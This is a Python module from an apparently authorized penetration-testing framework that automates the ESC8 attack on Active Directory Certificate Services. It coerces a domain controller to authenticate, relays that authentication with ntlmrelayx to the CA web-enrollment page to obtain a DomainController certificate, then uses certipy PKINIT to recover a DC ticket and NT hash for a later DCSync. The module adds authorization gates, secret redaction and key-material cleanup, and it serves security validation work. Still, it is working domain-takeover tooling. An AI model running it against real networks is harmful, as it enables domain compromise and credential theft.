"""ESC8 validation executor + the shared ADCS-relay-front base -- FULL (N1).

ESC8 is the coerce->relay->CA keystone toward Domain Admin (research 24NOV2026
3.3). It reuses the ADR-001 :class:`ProcessManager` listener chassis (like
NTLM-RELAY / COERCION): an ``ntlmrelayx --adcs`` listener is started, a coercion
trigger makes a privileged machine (the victim DC) authenticate, that auth is
relayed to the CA Web-Enrollment endpoint (``certsrv/certfnsh.asp``) WITHOUT EPA,
and a machine/DC certificate is issued; the issued PFX is then used for PKINIT.

    start  impacket-ntlmrelayx -t http://<ca_host>/certsrv/certfnsh.asp --adcs
               --template DomainController -smb2support                 (listener)
    coerce <victim_dc> -> <listener_host>                               (trigger)
    poll   for the issued-PFX artifact (<out>/*.pfx) / the cert-issued marker
    stop   the listener
    certipy-ad auth -pfx <dc>.pfx -dc-ip <dc>                           (PKINIT)
    terminal ok  <=> a cert was issued AND PKINIT succeeded
    ROLLBACK (D5): a cert was issued -> destroy the issued .pfx/.ccache key
        material (certipy has no revoke, #66157); verified by confirmed
        file-absence with the ESC1 non-vacuous rule (``removed>=1`` AND none
        remain). mutating -> a VERIFIED rollback is required.

Terminal fact: ``cert_issued_and_used`` (mutating). The PetitPotam/SMB relay,
certificate issuance, PKINIT, and key-material rollback were proved in the
authorized lab on 29 Nov 2026. The issued ``.pfx`` / the
recovered NT hash / the operator password are SECRETS: they live only in local
vars / argv (masked by :func:`redact_argv`) and never reach the receipt.

Scoring identity (the operator-supplied proof-truth facet): ESC8 keys on
``{host_id}`` -- ``target_identity`` resolves the CA host (the enrollment
endpoint) through ``config.host_aliases`` (for operator-supplied target identities).

Capability-state metadata (toward C): ``pre={S0_USER_CREDS}``, ``eff={DC_TGT}``
(the front yields a DC-context TGT that ``DCSync`` (``b1``) consumes).

H3 -- composed rollback: standalone, the per-edge rollback below destroys the
issued key material immediately. When invoked as a composable FRONT by the C
engine, this rollback DEFERS to chain teardown (so it does not destroy the
``.ccache``/``dc_tgt`` a downstream terminal like DCSync consumes). C honours
``composable_rollback_defers``; N1 only declares it (the deferral mechanism is C).

The observed issued-PFX artifact, certificate marker, and PKINIT marker are
required for proof. If another tool version changes them, the chain reports
inconclusive rather than fabricating an issuance.
"""
from __future__ import annotations

import ipaddress
import re
import shutil
import socket
from pathlib import Path
from typing import Any, Optional

from ..recommend import ParamSpec, ParamValue, values
from ..predicates import file_present_nonempty
from .. import proof
from .. import states
from ._reveal_common import key_material, pkinit_hashes
from ._rollback_common import key_material_obligation, key_material_paths
from .base import (SecretReveal, ValidationExecutor, ExecutorContext, StepRecord, RunResult,
                   redact_argv, Capability, CAP_CCACHE)
from .process_manager import poll_for_capture
from .coercion import COERCION_METHODS, coercion_trigger_argv, machine_account, _short_name


# ---- relay / certipy output markers (see module docstring) --------------------
# ntlmrelayx --adcs relayed the coerced auth and the CA issued a certificate.
_RE_ADCS_CERT_ISSUED = re.compile(
    r"(Base64 certificate|GOT certificate|Got certificate|"
    r"Saved certificate and private key|Successfully requested certificate|"
    r"certificate .*issued)", re.I)
# certipy auth: PKINIT succeeded (hash recovered / authenticated / TGT obtained).
_RE_AUTH_OK = re.compile(r"(Got hash|authenticated|Got TGT)", re.I)
# certipy auth: the credential cache the ticket was saved to (SECRET path).
_RE_CCACHE = re.compile(
    r"Saved credential cache to ['\"]?([^'\"\s]+\.ccache)", re.I)
_RE_AUTH_PRINCIPAL = re.compile(
    r"(?:Using principal:\s*|Got hash for\s+['\"]?)([A-Za-z0-9_.-]+\$)"
    r"(?:@[^\s'\"]+)?", re.I)


def _relay_binary() -> str:
    """Use the installed Impacket entry point on Kali and pip installations."""
    return next((name for name in ("impacket-ntlmrelayx", "ntlmrelayx.py")
                 if shutil.which(name)), "impacket-ntlmrelayx")


_SMB_ONLY_LISTENER = (
    "--no-http-server", "--no-wcf-server", "--no-raw-server",
    "--no-rpc-server", "--no-winrm-server", "--no-mssql-server",
    "--no-rdp-server",
)


def _routed_listener_ip(dc_ip: str) -> str:
    """Find the local interface the DC can reach, without sending a packet."""
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.connect((dc_ip, 445))
            address = sock.getsockname()[0]
    except OSError:
        return ""
    return address if address not in {"0.0.0.0", "127.0.0.1"} else ""


def _issued_pfx(out_dir: Path) -> Optional[str]:
    """First non-empty ``*.pfx`` the relay saved in the run dir (the issued cert's
    key material). SECRET: used in-process for PKINIT only, never stored."""
    try:
        for p in sorted(out_dir.glob("*.pfx")):
            if file_present_nonempty(str(p)):
                return str(p)
    except OSError:
        pass
    return None


class _ADCSRelayFrontExecutor(ValidationExecutor):
    """Shared base for the listener-based ADCS relay fronts (ESC8 HTTP Web-Enroll,
    ESC11 RPC ICPR). Subclasses set ``technique`` and build ``_listener_argv``."""
    recovers_credentials = True
    technique_class = "adcs"
    terminal_kind = "cert_issued_and_used"
    mutating = True
    verified_recipe = True
    # Capability-state metadata (toward C): a front from operator creds to a
    # DC-context TGT (PKINIT with the relayed/issued cert).
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.DC_TGT})
    # H3: per-edge rollback is standalone-only; composed, it defers to teardown.
    composable_rollback_defers = True

    # -- subclass hooks -------------------------------------------------------
    def _listener_argv(self, cfg, v: dict[str, Any]) -> list[str]:
        """Build the ntlmrelayx listener argv (transport-specific)."""
        raise NotImplementedError

    def _extra_param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        """Extra params beyond the common ADCS-relay set (ESC11 adds ``ca``)."""
        return []

    # ---------------------------------------------------------------- params
    def _common_param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        entity = finding.entity or {}
        ca_host_default = entity.get("ca_host") or finding.host or ""
        return [
            ParamSpec(
                name="ca_host", kind="target_host",
                description="The CA host exposing the enrollment endpoint we relay "
                            "to. Use its hostname so the endpoint resolves.",
                recommended=ca_host_default,
                rationale="The host of the aranum AD CS finding (#66142).",
            ),
            ParamSpec(
                name="victim_dc", kind="target_host",
                description="The privileged machine to coerce; its relayed NTLM auth "
                            "gets the DC/machine certificate. Defaults to the configured DC.",
                recommended=ctx.config.kdc_host or ctx.config.dc_ip,
                rationale="The coerced principal that feeds the relay listener.",
            ),
            ParamSpec(
                name="listener_host", kind="target_host",
                description="Host our ntlmrelayx listener binds / the coercion points "
                            "back at. Empty = framework-managed on the local interface.",
                recommended="",
                rationale="Framework-managed by default (ADR-001 Decision 2); "
                          "override for an operator-run relay box.",
                required=False,
            ),
            ParamSpec(
                name="template", kind="free",
                description="The certificate template to request via the relay.",
                recommended="DomainController",
                rationale="DomainController yields a DC-context cert for PKINIT; "
                          "override per the engagement (#66142 override model).",
            ),
            ParamSpec(
                name="method", kind="free",
                description="Coercion vector feeding the relay (auto/petitpotam/"
                            "printerbug/dfscoerce).",
                recommended="auto",
                rationale="Coercer multiplexer by default (research 3.3).",
                choices=list(COERCION_METHODS),
            ),
        ]

    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        return [*self._common_param_specs(ctx, finding),
                *self._extra_param_specs(ctx, finding)]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict[str, Any]:
        # ESC8/ESC11 facet keys on {host_id}: resolve the (overridable) CA host.
        ca_host = (params["ca_host"].value if "ca_host" in params else None) \
            or (finding.entity or {}).get("ca_host") or finding.host or ""
        return ctx.config.resolve_target_identity(ca_host)

    def steps_preview(self, ctx, finding, params) -> list[str]:
        v = values(params)
        listener = v.get("listener_host") or "<local>"
        return [
            f"start {' '.join(self._listener_argv(ctx.config, v))}",
            f"coerce ({v.get('method', 'auto')}) {v['victim_dc']} -> {listener}",
            "poll listener for the issued PFX artifact / cert-issued marker",
            "stop listener ; certipy-ad auth -pfx <issued>.pfx  (PKINIT)",
            "ROLLBACK (MUTATING): destroy issued .pfx/.ccache key material "
            "(certipy has no revoke; CA-DB hold is an N3 follow-up)",
        ]

    # ---------------------------------------------------------------- execute
    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        # Private recovery channel, populated before downstream proof/cleanup.
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact

        def finish_artifact(*args):
            artifact.update(self._artifact(*args))
            return artifact

        cfg = ctx.config
        v = values(params)
        ca_host = v["ca_host"]
        victim_dc = v.get("victim_dc") or ca_host
        listener_host = v.get("listener_host") or ""
        template = v.get("template") or "DomainController"
        method = v.get("method") or "auto"
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)

        steps: list[StepRecord] = []
        errors: list[str] = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode if res else None, note=note))

        if not listener_host:
            listener_host = _routed_listener_ip(cfg.dc_ip)
        if not listener_host:
            errors.append("listener_address_unavailable")
            return finish_artifact(steps, gate, mutation, None, False, errors)

        # Gate the active relay op (it mutates the CA DB -- a cert is issued).
        verdict = ctx.authorizer.authorize(
            "adcs_relay", {"ca_host": ca_host, "template": template, "victim_dc": victim_dc})
        if verdict == "denied":
            gate["classifier"] = "denied"
            gate["op"] = "adcs_relay"
            errors.append("gate_denied:adcs_relay")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        if verdict == "approved":
            gate["classifier"] = "approved"
            gate["op"] = "adcs_relay"

        # 1) start the ntlmrelayx --adcs listener (non-blocking).
        listener_argv = self._listener_argv(cfg, v)
        ctx._pending_teardown = key_material_obligation(out_dir)
        try:
            handle = ctx.proc_manager.start(listener_argv, cwd=str(out_dir))
        except OSError as exc:
            ctx._pending_teardown = None
            record("start_listener", listener_argv, None, False, note=f"spawn failed: {exc}")
            errors.append("listener_start_failed")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        record("start_listener", listener_argv, None, True,
               note=f"{self.technique} relay listener on {listener_host or '<local>'}")

        impersonated = machine_account(victim_dc) or victim_dc

        def capture_issued():
            nonlocal impersonated
            path = _issued_pfx(out_dir)
            if path:
                try:
                    ipaddress.ip_address(victim_dc)
                except ValueError:
                    pass
                else:
                    # An IP has no machine-account label. The relay's actual
                    # PFX filename is the best available identity until PKINIT.
                    impersonated = machine_account(Path(path).stem) or impersonated
            for reveal in key_material(self.technique, "pfx", impersonated, path):
                if reveal not in artifact["_reveal"]:
                    artifact["_reveal"].append(reveal)
            return path is not None

        # 2) coerce the victim; 3) poll for the issued-cert artifact / marker.
        try:
            trig_argv = coercion_trigger_argv(method, victim_dc, listener_host, cfg)
            res = ctx.runner.run(trig_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
            fired = not (res.timed_out or res.error)
            record("coerce_trigger", trig_argv, res, fired,
                   note=f"method={method}" + ("" if fired else " (trigger did not run)"))
            success = (lambda out: capture_issued()
                       or bool(_RE_ADCS_CERT_ISSUED.search(out)))
            _output, captured = poll_for_capture(
                ctx.proc_manager, handle, success=success,
                interval_s=cfg.poll_interval_s, timeout_s=cfg.tool_timeout_s)
        finally:
            capture_issued()
            final_out = ctx.proc_manager.stop(handle)

        captured = (captured or (_issued_pfx(out_dir) is not None)
                    or bool(_RE_ADCS_CERT_ISSUED.search(final_out)))
        record("cert_issued", listener_argv, RunResult(returncode=None), captured,
               note="CA issued a certificate via relay" if captured else "no certificate issued")
        if not captured:
            errors.append(f"{self.technique.lower()}_no_cert")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        mutation["applied"] = True                       # a cert WAS issued on the CA

        # 4) PKINIT with the issued pfx -> TGT + NT hash. Prefer the artifact the
        # relay saved (<out>/*.pfx); fall back to the <victim_dc>.pfx the relay
        # names when only the cert-issued marker was observed.
        pfx = _issued_pfx(out_dir) or str(
            out_dir / f"{(_short_name(victim_dc) or 'cert').lower()}.pfx")
        ctx._pending_teardown["pfx"] = pfx
        capture_issued()
        auth_argv = ["certipy-ad", "auth", "-pfx", pfx, "-dc-ip", cfg.dc_ip]
        res = ctx.runner.run(auth_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        auth_out = (res.stdout or "") + (res.stderr or "")
        auth_ok = bool(_RE_AUTH_OK.search(auth_out))
        authenticated_principal = _RE_AUTH_PRINCIPAL.search(auth_out)
        if authenticated_principal:
            impersonated = authenticated_principal.group(1)
            # The PFX was snapshotted during listener polling, before Certipy
            # revealed the actual machine principal. Correct its in-memory label.
            artifact["_reveal"] = [
                SecretReveal(r.technique, r.kind, impersonated, r.value)
                if r.kind == "pfx_base64" else r for r in artifact["_reveal"]]
        ccache = self._parse_ccache(auth_out, out_dir)
        ctx._pending_teardown["ccache"] = ccache
        artifact["_reveal"].extend(key_material(self.technique, "ccache", impersonated, ccache))
        artifact["_reveal"].extend(pkinit_hashes(self.technique, impersonated, auth_out))
        record("cert_auth", auth_argv, res, auth_ok,
               note="pkinit ok" if auth_ok else "pkinit failed")
        if not auth_ok:
            errors.append("cert_auth_failed")

        cert_used_ok = bool(captured and auth_ok)
        terminal_fact = proof.build_terminal_fact(
            self.terminal_kind, ok=cert_used_ok, impersonated=impersonated,
            predicate=(f"relayed {victim_dc}'s coerced NTLM auth to the {self.technique} CA "
                       f"enrollment endpoint on {ca_host}, obtained a {template} certificate, "
                       f"and used it for PKINIT as {impersonated}"),
            proof_token=proof.proof_token(self.technique, cfg.domain, ca_host, template,
                                          victim_dc, "relay_cert_pkinit"),
            extra={"ca_host": _short_name(ca_host), "template": template, "method": method})

        # 5) rollback OR defer (H3/B3). A cert was issued, so key material exists.
        if ctx.composed and self.mutating:
            # DEFER: keep the issued .pfx/.ccache alive so a downstream terminal
            # (e.g. DCSync consuming this DC_TGT) can use it; the engine runs the
            # destruction at chain teardown via teardown() and VERIFIES it before
            # calling the chain clean (H4). We do NOT destroy it here.
            steps.append(StepRecord(
                name="rollback_deferred", ok=True, argv_display=[], returncode=None,
                note="rollback DEFERRED to chain teardown (composed front)"))
            complete = bool(cert_used_ok and ctx._pending_teardown is not None)
            finish_artifact(steps, gate, mutation, terminal_fact, complete, errors)
            # Secret paths for the engine's deferred teardown; in-memory products
            # for threading. Neither reaches the receipt (_receipt_from ignores
            # both keys) -- H6.
            ctx._pending_teardown.update(
                method="destroy issued-cert key material (.pfx + .ccache)",
                paths=[p for p in (pfx, ccache) if p])
            artifact["teardown_obligation"] = ctx._pending_teardown
            artifact["_composed_products"] = {
                "ccache": ccache, "pfx": pfx, "principal": impersonated}
            return artifact

        # Standalone: destroy the key material immediately (verified rollback).
        self._rollback(ctx, mutation, steps, errors, pfx, ccache)
        if mutation["applied"]:
            errors.append(f"advisory:rotate_credentials:{impersonated}@{cfg.domain}")
        complete = bool(cert_used_ok and mutation["rollback"]["verified"])
        return finish_artifact(steps, gate, mutation, terminal_fact, complete, errors)

    # ---------------------------------------------------------------- composition (C)
    def produced(self, ctx, finding, params, artifact) -> list[Capability]:
        """Expose the issued cert's PKINIT ccache as a threadable ``DC_TGT`` (B2):
        a downstream DCSync authenticates as this machine principal via
        ``KRB5CCNAME``. The ccache PATH is a secret and stays in-memory only."""
        credentials = super().produced(ctx, finding, params, artifact)
        prod = artifact.get("_composed_products") or {}
        ccache = prod.get("ccache")
        if not ccache:
            return credentials
        return [Capability(state=states.DC_TGT, channel=CAP_CCACHE,
                           value=ccache, principal=prod.get("principal"))] + credentials

    def teardown(self, ctx, obligation) -> dict:
        """Deferred rollback (B3): destroy the issued key material the engine kept
        alive for composition -- the same functional rollback as standalone
        (certipy has no revoke, #66157), run at chain teardown and verified by
        confirmed file-absence (the ESC1 non-vacuous rule)."""
        paths = key_material_paths(obligation or {})
        if not paths:
            return {"performed": False, "verified": False, "method": None,
                    "note": "key material not confirmed destroyed"}
        if ctx.authorizer.authorize("rollback", {"composed": True}) == "denied":
            return {"performed": False, "verified": False,
                    "method": "destroy issued-cert key material (.pfx + .ccache)",
                    "note": "gate_denied:rollback"}
        steps: list[StepRecord] = []
        verified = self._destroy_key_material(paths, steps)
        return {"performed": True, "verified": verified,
                "method": "destroy issued-cert key material (.pfx + .ccache)",
                "note": (steps[-1].note if steps else "")}

    # ---------------------------------------------------------------- rollback
    def _rollback(self, ctx, mutation, steps, errors, pfx, ccache) -> None:
        """Destroy the issued key material (the functional rollback, mirroring
        ESC1): certipy cannot revoke, and the issued cert is a bearer credential,
        so destroying the only private-key copy (.pfx + PKINIT .ccache) is a
        complete functional rollback, verified by confirmed file-absence."""
        if not mutation["applied"]:
            return
        if ctx.authorizer.authorize("rollback", {"pfx_present": pfx is not None}) == "denied":
            errors.append("gate_denied:rollback")
            return
        mutation["rollback"]["performed"] = True
        mutation["rollback"]["method"] = "destroy issued-cert key material (.pfx + .ccache)"
        paths = [p for p in (pfx, ccache) if p]
        if ctx._pending_teardown is not None:
            paths.extend(key_material_paths(ctx._pending_teardown))
        destroyed = self._destroy_key_material(list(dict.fromkeys(paths)), steps)
        mutation["rollback"]["verified"] = destroyed
        if not destroyed:
            errors.append("rollback_unverified")

    @staticmethod
    def _destroy_key_material(paths, steps) -> bool:
        """Delete each key-material file; return True iff >=1 real artifact was
        destroyed AND none remain (the ESC1 non-vacuous rule: a never-present
        guessed path is NOT proof the issued credential was destroyed)."""
        targets = [Path(p) for p in paths if p]
        removed = 0
        for fp in targets:
            try:
                if fp.exists():
                    fp.unlink()
                    removed += 1
            except OSError:
                pass
        gone = all(not fp.exists() for fp in targets)
        verified = gone and removed >= 1
        steps.append(StepRecord(
            name="destroy_key_material", ok=verified, argv_display=[], returncode=None,
            note=(f"{removed} artifact(s) destroyed" if verified
                  else "key material not confirmed destroyed")))
        return verified

    @staticmethod
    def _parse_ccache(stdout: str, out_dir: Path) -> Optional[str]:
        """The credential-cache path certipy auth saved (SECRET: never stored)."""
        m = _RE_CCACHE.search(stdout)
        if not m:
            return None
        raw = m.group(1).strip()
        p = Path(raw)
        return str(p if p.is_absolute() else out_dir / p)

    @staticmethod
    def _artifact(steps, gate, mutation, terminal_fact, complete, errors) -> dict:
        return {"steps": [s.as_step() for s in steps], "gate": gate,
                "mutation": mutation, "terminal_fact": terminal_fact,
                "complete": complete, "errors": errors}


class ESC8Executor(_ADCSRelayFrontExecutor):
    technique = "ESC8"
    recipe_ref = ("Lab-verified ESC8: ntlmrelayx -t "
                  "http://<ca_host>/certsrv/certfnsh.asp --adcs "
                  "--template DomainController; coerce <victim_dc> to local SMB "
                  "listener; PKINIT with issued pfx; destroy key material")

    def _listener_argv(self, cfg, v: dict[str, Any]) -> list[str]:
        ca_host = v["ca_host"]
        template = v.get("template") or "DomainController"
        return [_relay_binary(), "-t",
                f"http://{ca_host}/certsrv/certfnsh.asp", "--adcs",
                "--template", template, "-smb2support", *_SMB_ONLY_LISTENER]
